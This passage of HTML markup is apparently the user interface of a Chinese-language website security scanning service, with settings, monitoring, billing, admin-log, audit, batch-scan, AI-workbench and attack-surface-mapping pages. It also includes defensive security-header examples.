        <div class="auth-form-switch">

          已有账号？<a onclick="toggleAuthForm('login')">去登录</a>

        </div>

      </div>

    </div>



    <!-- 已登录：显示用户信息 -->

    <div id="auth-logged" style="display:none">

      <div class="settings-user-row">

        <div>

          <div class="user-name" id="auth-display-name">用户</div>

          <div class="user-label" id="auth-user-role">已登录</div>

          <div class="user-credits" id="user-credits" style="font-size:12px;color:var(--text);margin-top:4px">额度：--</div>

        </div>

        <button class="auth-logout-btn" onclick="doLogout()">退出登录</button>

      </div>

    </div>

  </div>



  <!-- 账号统计 -->

  <div class="settings-group">

    <div class="settings-row-static">

      <div style="text-align:center;flex:1">

        <div class="num" id="stat-scan-count" style="color:var(--text-secondary);font-size:18px;font-weight:700">--</div>

        <div style="font-size:11px;color:var(--text-secondary);margin-top:2px">扫描次数</div>

      </div>

      <div style="text-align:center;flex:1;border-left:1px solid var(--border-light);border-right:1px solid var(--border-light)">

        <div class="num" id="stat-avg-score" style="color:var(--text-secondary);font-size:18px;font-weight:700">--</div>

        <div style="font-size:11px;color:var(--text-secondary);margin-top:2px">平均评分</div>

      </div>

      <div style="text-align:center;flex:1">

        <div class="num" id="stat-fixed-count" style="color:var(--text-secondary);font-size:18px;font-weight:700">--</div>

        <div style="font-size:11px;color:var(--text-secondary);margin-top:2px">已修复</div>

      </div>

    </div>

  </div>



  <!-- 设置菜单 -->

  <div class="settings-group">

    <div class="settings-group-title">扫描与成果</div>

    <div class="settings-row" onclick="showProfileTab('history')">

      <span>扫描历史</span>

      <span class="settings-arrow">&#x203A;</span>

    </div>

    <div class="settings-row" onclick="showProfileTab('knowledge')">

      <span>安全知识库</span>

      <span class="settings-arrow">&#x203A;</span>

    </div>

  </div>

  <div class="settings-group">

    <div class="settings-group-title">监控与告警</div>

    <div class="settings-row" onclick="showProfileTab('monitor')">

      <span>监控目标</span>

      <span class="settings-arrow">&#x203A;</span>

    </div>

    <div class="settings-row" onclick="showProfileTab('alerts')">

      <span>告警历史</span>

      <span class="settings-arrow">&#x203A;</span>

    </div>

  </div>

  <div class="settings-group">

    <div class="settings-group-title">额度与资产</div>

    <div class="settings-row" onclick="showProfileTab('credits')">

      <span>额度与使用记录</span>

      <span class="settings-arrow">&#x203A;</span>

    </div>

    <div class="settings-row" onclick="navigateTo('assets')">

      <span>资产管理</span>

      <span class="settings-arrow">&#x203A;</span>

    </div>

    <div class="settings-row" onclick="navigateTo('billing')">

      <span>购买积分套餐</span>

      <span class="settings-arrow">&#x203A;</span>

    </div>

  </div>

  <div class="settings-group">

    <div class="settings-group-title">系统与配置</div>

    <div class="settings-row" onclick="showProfileTab('settings')">

      <span>扫描设置</span>

      <span class="settings-arrow">&#x203A;</span>

    </div>

    <div class="settings-row" onclick="showProfileTab('notifications')">

      <span>通知设置</span>

      <span class="settings-arrow">&#x203A;</span>

    </div>
    <div class="settings-row" id="admin-logs-menu" style="display:none" onclick="showProfileTab('admin-logs')">
      <span>管理员日志</span>
      <span class="settings-arrow">&#x203A;</span>
    </div>
    <div class="settings-row" onclick="showProfileTab('scan-tasks')">
      <span>扫描任务管理</span>
      <span class="settings-arrow">&#x203A;</span>
    </div>

    <div class="settings-row" onclick="showProfileTab('ai-config')">

      <span>安全顾问配置</span>

      <span class="settings-arrow">&#x203A;</span>

    </div>

  </div>



  <!-- 接口令牌 -->

  <div class="settings-group">

    <div class="settings-group-title">接口令牌</div>

    <div class="settings-row-static">

      <input type="text" id="api-token-input" readonly value="登录后显示 令牌" style="flex:1;background:#2b2b2b;color:var(--text-secondary);font-family:monospace;font-size:11px" />

      <button class="fixer-btn secondary" style="height:32px;padding:0 12px;font-size:12px" onclick="copyApiToken()">复制</button>

    </div>

    <p style="font-size:11px;color:var(--text-secondary);margin-top:6px">此 令牌 用于 API 调用身份认证，登录后自动生成。令牌 会在服务端密钥变更或过期后失效。</p>

  </div>



  <!-- 扫描历史面板 -->

  <div id="profile-tab-history" class="profile-tab" style="display:none">

    <div class="card">

      <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:12px">

        <div class="card-title">扫描历史</div>

        <button class="fixer-btn secondary" style="height:36px;padding:0 14px;font-size:12px" onclick="clearScanHistory()">清空历史</button>

      </div>

      <!-- 风险趋势 -->

      <div id="history-trend-wrap" style="margin-bottom:16px;display:none">

        <div style="font-size:13px;font-weight:600;margin-bottom:8px">最近 5 次风险趋势</div>

        <div id="history-trend-chart" style="height:60px"></div>

      </div>

      <!-- 对比模式工具栏 -->

      <div id="history-compare-bar" style="display:none;align-items:center;gap:8px;margin-bottom:12px;padding:10px;background:var(--bg);border-radius:2px;border:1px solid var(--border)">

        <span style="font-size:12px;color:var(--text-secondary)">已选择 <strong id="history-compare-count">0</strong> 项</span>

        <button class="fixer-btn secondary" style="height:32px;padding:0 12px;font-size:12px;margin-left:auto" onclick="cancelHistoryCompare()">取消</button>

        <button class="fixer-btn primary" style="height:32px;padding:0 12px;font-size:12px" id="history-compare-btn" onclick="doHistoryCompare()" disabled>对比</button>

      </div>

      <div id="scan-history-list"></div>

      <div id="history-pagination" class="pagination-bar" style="display:none"></div>

    </div>

  </div>



  <!-- 安全知识库面板 -->

  <div id="profile-tab-knowledge" class="profile-tab" style="display:none">

    <div class="card">

      <div class="card-title">安全响应头速查</div>

      <div class="finding-section" style="margin-top:10px">

        <h4>Strict-Transport-Security (HSTS)</h4>

        <p>强制浏览器使用 HTTPS，防止 SSL 剥离攻击。</p>

        <div class="code-block" style="margin-top:6px">add_header Strict-Transport-Security "max-age=31536000; includeSubDomains" always;</div>

      </div>

      <div class="finding-section">

        <h4>Content-Security-Policy (CSP)</h4>

        <p>限制页面可加载的资源来源，防止 XSS 攻击。</p>

        <div class="code-block" style="margin-top:6px">add_header Content-Security-Policy "default-src 'self'; script-src 'self'; frame-ancestors 'none'" always;</div>

      </div>

      <div class="finding-section">

        <h4>X-Frame-Options</h4>

        <p>防止网站被嵌入到恶意 iframe 中（点击劫持）。</p>

        <div class="code-block" style="margin-top:6px">add_header X-Frame-Options "DENY" always;</div>

      </div>

      <div class="finding-section">

        <h4>X-Content-Type-Options</h4>

        <p>禁止浏览器进行 MIME 类型嗅探。</p>

        <div class="code-block" style="margin-top:6px">add_header X-Content-Type-Options "nosniff" always;</div>

      </div>

    </div>

  </div>



  <!-- 监控目标面板 -->

  <div id="profile-tab-monitor" class="profile-tab" style="display:none">

    <div class="card">

      <div class="card-title">监控目标管理</div>

      <p class="card-desc" style="margin-bottom:14px">添加需要定期扫描的网站 URL，系统将按设定频率自动扫描。</p>

      <div class="monitor-add-row">

        <input type="url" id="monitor-url-input" placeholder="输入网址，例如 https://示例.com" />

        <select id="monitor-freq-select">

          <option value="daily">每天</option>

          <option value="weekly">每周</option>

          <option value="none">不扫描</option>

        </select>

        <button class="monitor-add-btn" onclick="addMonitorTarget()"> 添加</button>

      </div>

      <div id="monitor-target-list"></div>

    </div>

  </div>



  <!-- 告警历史面板 -->

  <div id="profile-tab-alerts" class="profile-tab" style="display:none">

    <div class="card">

      <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:12px">

        <div class="card-title">告警历史</div>

        <button class="fixer-btn secondary" style="height:36px;padding:0 14px;font-size:12px" onclick="markAllAlertsRead()">全部已读</button>

      </div>

      <div id="alerts-list" style="min-height:60px"></div>

      <div id="alerts-pagination" class="pagination-bar" style="display:none"></div>

    </div>

  </div>



  <!-- 设置面板 -->

  <div id="profile-tab-settings" class="profile-tab" style="display:none">

    <div class="card">

      <div class="card-title" data-i18n="scanSettings">扫描设置</div>

      <div class="settings-row-static" style="margin-top:10px">
        <span data-i18n="language">界面语言 / Language</span>
        <select id="ui-language-select" onchange="setUILanguage(this.value)" style="min-width:150px;padding:7px;border:1px solid var(--border);border-radius:4px;background:var(--bg);color:var(--text)">
          <option value="zh-CN">简体中文</option>
          <option value="en-US">English</option>
        </select>
      </div>

      <div class="settings-row" style="margin-top:10px" onclick="toggleSetting(this, 'auto-save')">

        <span data-i18n="autoSave">自动保存扫描结果</span>

        <span class="settings-toggle on" id="setting-auto-save" data-enabled="true"></span>

      </div>

      <div class="settings-row" onclick="toggleSetting(this, 'darkMode')">

        <span data-i18n="darkMode">深色模式</span>

        <span class="settings-toggle" id="setting-darkMode" data-enabled="false"></span>

      </div>

      <div class="settings-row" onclick="toggleSetting(this, 'notify')">

        <span data-i18n="scanNotify">扫描完成提醒</span>

        <span class="settings-toggle on" id="setting-notify" data-enabled="true"></span>

      </div>

    </div>

  </div>



  <!-- 通知设置面板 -->

  <div id="profile-tab-notifications" class="profile-tab" style="display:none">

    <div class="card">

      <div class="card-title">通知设置</div>

      <p class="card-desc" style="margin-bottom:14px">配置告警通知方式，支持邮件和 Webhook（钉钉/企业微信/飞书）。</p>

      <div style="margin-bottom:12px">

        <label style="font-size:13px;font-weight:600;display:block;margin-bottom:6px">通知邮箱</label>

        <input type="email" id="notify-email-input" placeholder="name@example.com" style="width:100%;padding:10px;border:1px solid var(--border);border-radius:2px;font-size:13px;background:var(--bg);color:var(--text)" />

      </div>

      <div style="margin-bottom:12px">

        <label style="font-size:13px;font-weight:600;display:block;margin-bottom:6px">Webhook 地址</label>

        <input type="url" id="notify-webhook-input" placeholder="https://oapi.dingtalk.com/robot/send?access_令牌=你的令牌" style="width:100%;padding:10px;border:1px solid var(--border);border-radius:2px;font-size:13px;background:var(--bg);color:var(--text)" />

        <p style="font-size:12px;color:var(--text-secondary);margin-top:4px">支持钉钉、企业微信、飞书等 Markdown Webhook</p>

      </div>

      <div style="margin-bottom:16px">

        <label style="font-size:13px;font-weight:600;display:block;margin-bottom:6px">告警阈值</label>

        <select id="notify-threshold-select" style="width:100%;padding:10px;border:1px solid var(--border);border-radius:2px;font-size:13px;background:var(--bg);color:var(--text)">

          <option value="critical">仅严重 (Critical)</option>

          <option value="high">高危及以上 (High+)</option>

          <option value="medium">中危及以上 (Medium+)</option>

          <option value="low">低危及以上 (Low+)</option>

          <option value="all">全部通知</option>

        </select>

      </div>

      <button class="fixer-btn primary" style="width:100%" onclick="saveNotificationSettings()">保存设置</button>

    </div>

  </div>



  <!-- 额度与使用记录面板 -->

  <div id="profile-tab-credits" class="profile-tab" style="display:none">

    <div class="card">

      <div class="card-title">额度与使用记录</div>

      <div style="display:flex;align-items:center;gap:12px;margin:14px 0;padding:14px;background:var(--bg);border:1px solid var(--border);border-radius:2px">

        <div>

          <div style="font-size:12px;color:var(--text-secondary)">当前额度</div>

          <div id="credits-balance" style="font-size:24px;font-weight:700;color:var(--warning)">--</div>

        </div>

        <button class="fixer-btn secondary" style="margin-left:auto;height:32px;padding:0 14px;font-size:12px" onclick="loadCreditsUsage()">刷新</button>

      </div>

      <div id="credits-usage-list" style="min-height:60px">

        <div style="text-align:center;padding:20px;color:var(--text-secondary)">正在读取使用记录...</div>

      </div>

      <div id="credits-pagination" class="pagination-bar" style="display:none"></div>

    </div>

  </div>



  <!-- 安全顾问配置面板 -->

  <div id="profile-tab-admin-logs" class="profile-tab" style="display:none">
    <div class="card">
      <div class="card-title">管理员日志</div>
      <p class="card-desc">查看账号操作记录与邮件投递状态。邮箱地址已脱敏，邮件正文和验证令牌不会保存。</p>
      <div style="margin-top:16px;font-size:13px;font-weight:600">操作审计日志</div>
      <div id="admin-audit-summary" style="margin-top:10px">正在读取统计...</div>
      <div id="admin-dashboard-stats" style="margin-top:12px">正在读取趋势统计...</div>
      <div style="margin-top:20px;font-size:13px;font-weight:600">用户管理</div>
      <p class="card-desc">账号联系方式仅脱敏展示；角色调整和停用操作需要二次确认。</p>
      <div style="display:flex;gap:8px;flex-wrap:wrap;margin-top:10px">
        <input id="admin-user-query" placeholder="用户名、邮箱或手机号" style="max-width:220px">
        <select id="admin-user-role" style="max-width:120px"><option value="">全部角色</option><option value="admin">管理员</option><option value="member">成员</option><option value="viewer">只读</option></select>
        <select id="admin-user-active" style="max-width:120px"><option value="">全部状态</option><option value="1">正常</option><option value="0">已停用</option></select>
        <button class="btn btn-secondary" id="admin-user-filter">查询用户</button>
      </div>
      <div id="admin-user-list" style="margin-top:10px">正在读取用户...</div>
      <div style="display:flex;gap:8px;flex-wrap:wrap;margin-top:10px">
        <select id="admin-log-days" style="max-width:120px"><option value="7">近 7 天</option><option value="30" selected>近 30 天</option><option value="90">近 90 天</option><option value="365">近 365 天</option></select>
        <input id="admin-log-username" placeholder="用户名" style="max-width:140px">
        <input id="admin-log-target" placeholder="目标或资源编号" style="max-width:160px">
         <input id="admin-log-action" placeholder="操作类型" style="max-width:140px">
         <input id="admin-log-resource-type" placeholder="资源类型" style="max-width:120px">
         <select id="admin-log-status" style="max-width:120px"><option value="">全部结果</option><option value="success">成功</option><option value="failure">失败</option><option value="error">异常</option></select>
         <button class="btn btn-secondary" id="admin-log-filter">筛选</button>
         <button class="btn btn-secondary" id="admin-log-export">导出 CSV</button>
      </div>
      <div id="admin-audit-logs" style="margin-top:10px"></div>
      <div style="margin-top:20px;font-size:13px;font-weight:600">邮件投递日志</div>
      <div id="admin-email-logs" style="margin-top:10px"></div>
    </div>
  </div>

  <div id="profile-tab-scan-tasks" class="profile-tab" style="display:none">
    <div class="card">
      <div class="card-title">扫描任务管理</div>
      <p class="card-desc">统一查看批量扫描进度，可暂停排队任务、恢复或取消任务。</p>
      <div id="scan-task-list" style="margin-top:12px">正在读取任务...</div>
    </div>
  </div>

  <div id="profile-tab-ai-config" class="profile-tab" style="display:none">

    <div class="card">

      <div class="card-title">安全顾问配置</div>

      <div style="margin-top:14px">

        <label style="display:block;font-size:13px;color:var(--text-secondary);margin-bottom:6px">接口密钥</label>

        <div style="display:flex;gap:8px">

          <input id="ai-config-apikey" type="password" placeholder="sk-你的密钥" style="flex:1;padding:10px 12px;border:1px solid var(--border);border-radius:2px;font-size:13px;background:var(--bg);color:var(--text)" />

          <button onclick="toggleApiKeyVisibility()" id="ai-config-eye" style="background:var(--bg-secondary);border:1px solid var(--border);border-radius:2px;padding:0 12px;cursor:pointer;font-size:13px;color:var(--text-secondary)">显示</button>

        </div>

        <div style="font-size:11px;color:var(--text-lighter);margin-top:4px">接口密钥 仅保存在浏览器本地，不会上传到服务器。</div>

      </div>

      <div style="margin-top:14px">

        <label style="display:block;font-size:13px;color:var(--text-secondary);margin-bottom:6px">模型提供商</label>

        <select id="ai-config-provider" style="width:100%;padding:10px 12px;border:1px solid var(--border);border-radius:2px;font-size:13px;background:var(--bg);color:var(--text)">

          <option value="openai">打开AI (GPT-4)</option>

        </select>

      </div>

      <div style="margin-top:14px">

        <label style="display:block;font-size:13px;color:var(--text-secondary);margin-bottom:6px">模型名称</label>

        <input id="ai-config-model" type="text" placeholder="例如：gpt-4o-mini" style="width:100%;padding:10px 12px;border:1px solid var(--border);border-radius:2px;font-size:13px;background:var(--bg);color:var(--text)" />

      </div>

      <div class="settings-row" style="margin-top:14px" onclick="toggleAISetting('useLLM')">

        <span>启用 LLM（优先调用真实大模型）</span>

        <span class="settings-toggle on" id="setting-useLLM" data-enabled="true"></span>

      </div>

      <div style="margin-top:14px;display:flex;gap:8px">

        <button onclick="saveAIConfig()" style="flex:1;background:var(--primary);color:#fff;border:1px solid var(--primary-dark);padding:10px;border-radius:2px;cursor:pointer;font-size:13px;font-weight:500">保存配置</button>

        <button onclick="clearAIConfig()" style="flex:1;background:var(--bg);color:var(--text);border:1px solid var(--border);padding:10px;border-radius:2px;cursor:pointer;font-size:13px">清除配置</button>

      </div>

    </div>

  </div>



</div>



<!-- 计费套餐页面 -->

<div class="page" id="page-billing">

  <div class="workbench-header">

    <h1 class="workbench-title">服务套餐</h1>

    <span class="workbench-subtitle">购买积分套餐，按量使用扫描与修复服务</span>

  </div>



  <div class="card" style="margin-bottom:16px">

    <div class="card-title">选择套餐</div>

    <p class="card-desc" style="margin-bottom:14px">额度用于体检、复测、修复验证、报告导出和审计留痕，购买后即时到账。</p>

    <div id="billing-plans-list" style="min-height:80px">

      <div style="text-align:center;padding:20px;color:var(--text-secondary)">正在加载服务套餐...</div>

    </div>

  </div>



  <div class="card">

    <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:12px">

      <div class="card-title">服务记录</div>

      <button class="fixer-btn secondary" style="height:32px;padding:0 14px;font-size:12px" onclick="loadBillingPage()">刷新</button>

    </div>

    <div id="billing-records-list" style="min-height:60px">

      <div style="text-align:center;padding:20px;color:var(--text-secondary)">正在读取充值记录...</div>

    </div>

    <div id="billing-records-pagination" class="pagination-bar" style="display:none"></div>

  </div>

</div>



<div class="page" id="page-audit">

  <div class="workbench-header">

    <h1 class="workbench-title">源码与上线审计</h1>

    <span class="workbench-subtitle">用于检查网站是否存在源码泄露、源码映射暴露、目录索引、敏感文件与上线前基础风险</span>

  </div>



  <div class="card" style="margin-bottom:16px">

    <div class="card-title">审计说明</div>

    <p class="card-desc" style="margin-bottom:14px">这里不是本地仓库的静态代码审计，而是针对目标网站的源码泄露与上线前安全审计。输入网址后，系统会复用现有扫描能力，重点筛查 source map、目录索引、敏感文件、HTML 注释、调试信息、配置暴露与高风险外链，并输出可交付的审计结论。</p>

    <div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(220px,1fr));gap:12px">

      <div style="padding:12px 14px;border:1px solid var(--border);border-radius:2px;background:var(--bg)"><strong>1. 源码泄露</strong><div style="font-size:12px;color:var(--text-secondary);margin-top:4px">检查 .map、source map、HTML 注释、目录索引、调试输出等风险。</div></div>

      <div style="padding:12px 14px;border:1px solid var(--border);border-radius:2px;background:var(--bg)"><strong>2. 上线检查</strong><div style="font-size:12px;color:var(--text-secondary);margin-top:4px">检查常见安全响应头、敏感路径、登录态与重定向风险。</div></div>

      <div style="padding:12px 14px;border:1px solid var(--border);border-radius:2px;background:var(--bg)"><strong>3. 结果输出</strong><div style="font-size:12px;color:var(--text-secondary);margin-top:4px">输出命中项、证据片段、置信度与可直接交付的结论。</div></div>

      <div style="padding:12px 14px;border:1px solid var(--border);border-radius:2px;background:var(--bg)"><strong>4. 复测建议</strong><div style="font-size:12px;color:var(--text-secondary);margin-top:4px">给出修复方向、复测建议与二次核验重点。</div></div>

    </div>

  </div>



  <div class="card" style="margin-bottom:16px">

    <div class="card-title">执行审计</div>

    <div style="display:grid;gap:12px;margin-top:12px">

      <div>

        <label for="audit-url" style="display:block;margin-bottom:6px;font-size:13px;font-weight:600">目标网址</label>

        <input id="audit-url" type="url" placeholder="输入网站地址，例如 https://example.com" style="width:100%;padding:12px 14px;border:1px solid var(--border);border-radius:2px;font-size:14px;background:var(--bg);color:var(--text)" />

      </div>

      <label class="scan-checkbox" style="margin:0">

        <input id="audit-auth-check" type="checkbox" onchange="document.getElementById('audit-run-btn').disabled=!this.checked" />

        <span>我已确认目标属于授权范围，不涉及受限目标</span>

      </label>

      <div style="display:flex;flex-wrap:wrap;gap:10px;align-items:center">

        <button id="audit-run-btn" class="btn btn-primary" onclick="runAuditWorkbench()" disabled>开始审计</button>

        <button class="btn btn-secondary" onclick="fillAuditTargetFromScan()">使用当前扫描网址</button>

        <button class="btn btn-secondary" onclick="downloadAuditReport()">导出审计 PDF</button>

      </div>

      <div id="audit-status" style="font-size:13px;color:var(--text-secondary)">请输入网址后开始审计。</div>

    </div>

  </div>



  <div class="card">

    <div class="card-title">审计结果</div>

    <div id="audit-result" style="margin-top:12px;min-height:120px">

      <div style="text-align:center;padding:24px 16px;color:var(--text-secondary)">审计结果会显示在这里。</div>

    </div>

  </div>

</div>



<!-- Batch Scan Modal -->

<div class="modal" id="batch-scan-modal" style="display:none;position:fixed;inset:0;background:rgba(0,0,0,0.5);z-index:1000;align-items:center;justify-content:center">

  <div class="modal-content" style="background:var(--card);border:1px solid var(--border);border-radius:2px;padding:20px;max-width:520px;width:92vw;max-height:85vh;overflow-y:auto">

    <div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:14px">

      <h3 style="margin:0;font-size:16px">批量体检</h3>

      <button onclick="closeBatchScanModal()" aria-label="关闭批量体检" style="background:none;border:none;font-size:20px;cursor:pointer;color:var(--text-secondary)">×</button>

    </div>

    <div style="font-size:12px;color:var(--text-secondary);margin-bottom:8px">每行一个 URL，最多 5 个。建议先用快速模式体检公开测试站点：</div>

    <textarea id="batch-urls" placeholder="https://示例.com&#10;https://测试站点.com&#10;https://样例.org" style="width:100%;min-height:120px;padding:10px;border:1px solid var(--border);border-radius:2px;font-family:monospace;font-size:12px;background:var(--bg);color:var(--text);resize:vertical"></textarea>

    <div style="margin:10px 0;display:flex;align-items:center;gap:6px;font-size:12px">

      <input type="checkbox" id="batch-deep" style="cursor:pointer" />

      <label for="batch-deep" style="cursor:pointer;color:var(--text-secondary)">深度扫描（含 XSS/SQLi 注入测试）</label>

    </div>

    <label class="scan-checkbox" style="margin-bottom:10px">

      <input id="batch-auth-check" type="checkbox" onchange="document.getElementById('batch-go-btn').disabled=!this.checked" />

      <span>我已确认目标属于授权范围，不涉及受限目标</span>

    </label>

    <div id="batch-results" style="margin-top:12px"></div>

    <div style="display:flex;gap:8px;margin-top:14px">

      <button onclick="closeBatchScanModal()" style="flex:1;background:var(--bg);color:var(--text);border:1px solid var(--border);padding:10px;border-radius:2px;cursor:pointer">关闭</button>

      <button onclick="doBatchScan()" id="batch-go-btn" disabled style="flex:1;background:var(--primary);color:#fff;border:1px solid var(--primary-dark);padding:10px;border-radius:2px;cursor:pointer;font-weight:500">开始批量体检</button>

    </div>

  </div>

</div>



<div class="page" id="page-wb">
  <style>
    .wb-shell{display:flex;height:calc(100vh - 120px);min-height:520px;gap:12px;padding:12px;box-sizing:border-box}
    .wb-sidebar{width:240px;flex-shrink:0;background:var(--card,#1e293b);border:1px solid rgba(255,255,255,.08);border-radius:8px;display:flex;flex-direction:column;overflow:hidden}
    .wb-sidebar-head{padding:12px;display:flex;align-items:center;justify-content:space-between;gap:8px;border-bottom:1px solid rgba(255,255,255,.06)}
    .wb-logo{font-weight:700;font-size:15px}
    .wb-new-btn{background:#4b6eaf;color:#fff;border:none;border-radius:6px;padding:6px 10px;font-size:12px;cursor:pointer;white-space:nowrap}
    .wb-session-list{flex:1;overflow-y:auto;padding:6px}
    .wb-session-item{padding:10px 12px;border-radius:6px;cursor:pointer;margin-bottom:4px;font-size:13px;color:#cbd5e1;word-break:break-all}
    .wb-session-item:hover{background:rgba(255,255,255,.05)}
    .wb-session-item.active{background:rgba(75,110,175,.25);color:#fff}
    .wb-sess-title{white-space:nowrap;overflow:hidden;text-overflow:ellipsis;font-weight:500}
    .wb-session-item .wb-sess-meta{font-size:11px;color:#64748b;margin-top:3px;display:flex;justify-content:space-between;gap:6px;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
    .wb-session-item .wb-sess-del{opacity:0;color:#f87171}
    .wb-session-item:hover .wb-sess-del{opacity:1}
    .wb-tip{padding:10px 12px;font-size:11px;color:#64748b;border-top:1px solid rgba(255,255,255,.06)}
    .wb-main{flex:1;background:var(--card,#1e293b);border:1px solid rgba(255,255,255,.08);border-radius:8px;display:flex;flex-direction:column;overflow:hidden}
    .wb-chat{flex:1;overflow-y:auto;padding:16px;display:flex;flex-direction:column;gap:12px}
    .wb-empty{margin:auto;text-align:center;color:#94a3b8;max-width:420px}
    .wb-empty h3{color:#e5e7eb;margin:0 0 8px}
    .wb-msg{max-width:82%;display:flex;gap:8px}
    .wb-msg.user{align-self:flex-end;flex-direction:row-reverse}
    .wb-avatar{width:30px;height:30px;border-radius:50%;background:#4b6eaf;color:#fff;font-size:12px;display:flex;align-items:center;justify-content:center;flex-shrink:0}
    .wb-msg.user .wb-avatar{background:#0ea5e9}
    .wb-bubble{background:rgba(255,255,255,.05);border:1px solid rgba(255,255,255,.08);border-radius:10px;padding:10px 12px;font-size:14px;line-height:1.6;word-break:break-word;white-space:pre-wrap}
    .wb-msg.user .wb-bubble{background:rgba(75,110,175,.2)}
    .wb-bubble code{background:rgba(0,0,0,.3);padding:2px 5px;border-radius:3px;font-size:13px}
    .wb-bubble pre{background:rgba(0,0,0,.35);padding:10px;border-radius:6px;overflow-x:auto;font-size:12px;margin:6px 0}
    .wb-tool-card{background:rgba(14,165,233,.08);border:1px solid rgba(14,165,233,.3);border-radius:8px;padding:10px 12px;font-size:13px;color:#bae6fd;margin:6px 0}
    .wb-tool-card .wb-tool-name{font-weight:700;color:#38bdf8}
    .wb-composer{border-top:1px solid rgba(255,255,255,.08);padding:10px 12px;background:rgba(0,0,0,.15)}
    .wb-composer textarea{width:100%;box-sizing:border-box;background:rgba(0,0,0,.25);border:1px solid rgba(255,255,255,.1);border-radius:8px;color:#e5e7eb;padding:10px;font-size:14px;resize:none;min-height:54px;max-height:160px;font-family:inherit}
    .wb-composer textarea:focus{outline:none;border-color:#4b6eaf}
    .wb-composer-bar{display:flex;align-items:center;justify-content:space-between;margin-top:8px}
    .wb-status{font-size:11px;color:#94a3b8}
    .wb-send-btn{background:#4b6eaf;color:#fff;border:none;border-radius:6px;padding:7px 20px;font-size:13px;cursor:pointer;font-weight:600}
    .wb-send-btn:disabled{opacity:.5;cursor:not-allowed}
    @media(max-width:720px){.wb-sidebar{display:none}.wb-shell{padding:6px}}
  </style>
  <div class="wb-shell">
    <aside class="wb-sidebar">
      <div class="wb-sidebar-head">
        <span class="wb-logo">AI 工作台</span>
        <button class="wb-new-btn" id="wb-new-session">+ 新对话</button>
      </div>
      <div class="wb-session-list" id="wb-session-list"></div>
      <div class="wb-tip">仅对授权目标进行安全测试</div>
    </aside>
    <section class="wb-main">
      <div class="wb-chat" id="wb-chat"></div>
      <div class="wb-composer">
        <textarea id="wb-input" placeholder="描述测试目标与授权范围，例如：帮我扫描 example.com"></textarea>
        <div class="wb-composer-bar">
          <span class="wb-status" id="wb-status">加载中…</span>
          <button class="wb-send-btn" id="wb-send">发送</button>
        </div>
      </div>
    </section>
  </div>
</div>

<div class="page" id="page-surface">
  <style>
    .sf-wrap{max-width:960px;margin:0 auto;padding:16px}
    .sf-card{background:var(--card,#1e293b);border:1px solid rgba(255,255,255,.08);border-radius:10px;padding:16px;margin-bottom:14px}
    .sf-title{font-size:16px;font-weight:700;margin:0 0 4px}
    .sf-desc{font-size:12px;color:#94a3b8;margin:0 0 14px;line-height:1.6}
    .sf-row{display:flex;gap:10px;flex-wrap:wrap;align-items:flex-end}
    .sf-field{flex:1;min-width:240px}
    .sf-field label{display:block;font-size:12px;color:#cbd5e1;margin-bottom:5px}
    .sf-field input{width:100%;box-sizing:border-box;background:rgba(0,0,0,.25);border:1px solid rgba(255,255,255,.12);border-radius:7px;color:#e5e7eb;padding:9px 11px;font-size:13px}
    .sf-field input:focus{outline:none;border-color:#4b6eaf}
    .sf-check{display:flex;align-items:center;gap:6px;font-size:12px;color:#cbd5e1;margin-top:10px}
    .sf-btn{background:#4b6eaf;color:#fff;border:none;border-radius:7px;padding:9px 20px;font-size:13px;font-weight:600;cursor:pointer}
    .sf-btn:disabled{opacity:.5;cursor:not-allowed}
    .sf-status{font-size:12px;color:#94a3b8;margin-top:8px;min-height:16px}
    .sf-grid{display:grid;grid-template-columns:1fr;gap:14px}
    @media(min-width:760px){.sf-grid{grid-template-columns:1fr 1fr}}
    .sf-section h4{margin:0 0 8px;font-size:13px;color:#e5e7eb;display:flex;justify-content:space-between;align-items:center}
    .sf-section h4 .cnt{font-size:11px;color:#94a3b8;font-weight:400}
    .sf-list{max-height:240px;overflow-y:auto;font-size:12px}
    .sf-row-item{display:flex;justify-content:space-between;gap:8px;padding:6px 0;border-bottom:1px solid rgba(255,255,255,.05);color:#cbd5e1}
    .sf-tag{font-size:10px;padding:1px 6px;border-radius:4px;background:rgba(14,165,233,.15);color:#38bdf8;white-space:nowrap}
    .sf-tag.open{background:rgba(115,201,144,.15);color:#73c990}
    .sf-empty{text-align:center;color:#64748b;font-size:12px;padding:16px}
  </style>
  <div class="sf-wrap">
    <div class="sf-card">
      <h2 class="sf-title">攻击面测绘</h2>
      <p class="sf-desc">对授权目标的子域、开放端口、服务指纹与敏感路径做轻量主动探测，帮助梳理暴露面。非演示目标需勾选授权确认。</p>
      <div class="sf-row">
        <div class="sf-field">
          <label>目标 URL</label>
          <input id="sf-url" placeholder="https://example.com" />
        </div>
        <div class="sf-field" style="flex:0 0 auto">
          <button class="sf-btn" id="sf-run">开始测绘</button>
        </div>
      </div>
      <label class="sf-check"><input type="checkbox" id="sf-auth" /> 我已获得该目标的书面授权，允许进行主动探测</label>
      <div class="sf-status" id="sf-status"></div>
    </div>
    <!-- 空态时页面下半屏本来是空的：把「测什么、怎么用」摊开，比留白有用 -->
    <div class="sf-card" id="sf-about">
      <h4 class="sf-title" style="font-size:13px">测绘范围</h4>
      <div class="sf-grid">
        <div class="sf-section"><h4>子域枚举</h4><div class="sf-desc" style="margin:0">按常见前缀与证书字段反查，只做解析与存活判断，不爆破。</div></div>
        <div class="sf-section"><h4>端口与服务</h4><div class="sf-desc" style="margin:0">仅探测常见 Web 端口，读取响应头与服务指纹，不做协议混淆。</div></div>
        <div class="sf-section"><h4>敏感路径</h4><div class="sf-desc" style="margin:0">检查备份文件、目录索引、调试页等已知暴露位置，命中即记录证据。</div></div>
        <div class="sf-section"><h4>结果落地</h4><div class="sf-desc" style="margin:0">测绘结果只在本机展示，可对照扫描页做定向体检，不对外发送。</div></div>
      </div>
    </div>
    <div id="sf-result" style="display:none">
      <div class="sf-card">
        <div class="sf-grid">
          <div class="sf-section"><h4>子域发现 <span class="cnt" id="sf-cnt-sub"></span></h4><div class="sf-list" id="sf-sub"></div></div>
          <div class="sf-section"><h4>开放端口 <span class="cnt" id="sf-cnt-port"></span></h4><div class="sf-list" id="sf-port"></div></div>
          <div class="sf-section"><h4>敏感路径 <span class="cnt" id="sf-cnt-path"></span></h4><div class="sf-list" id="sf-path"></div></div>
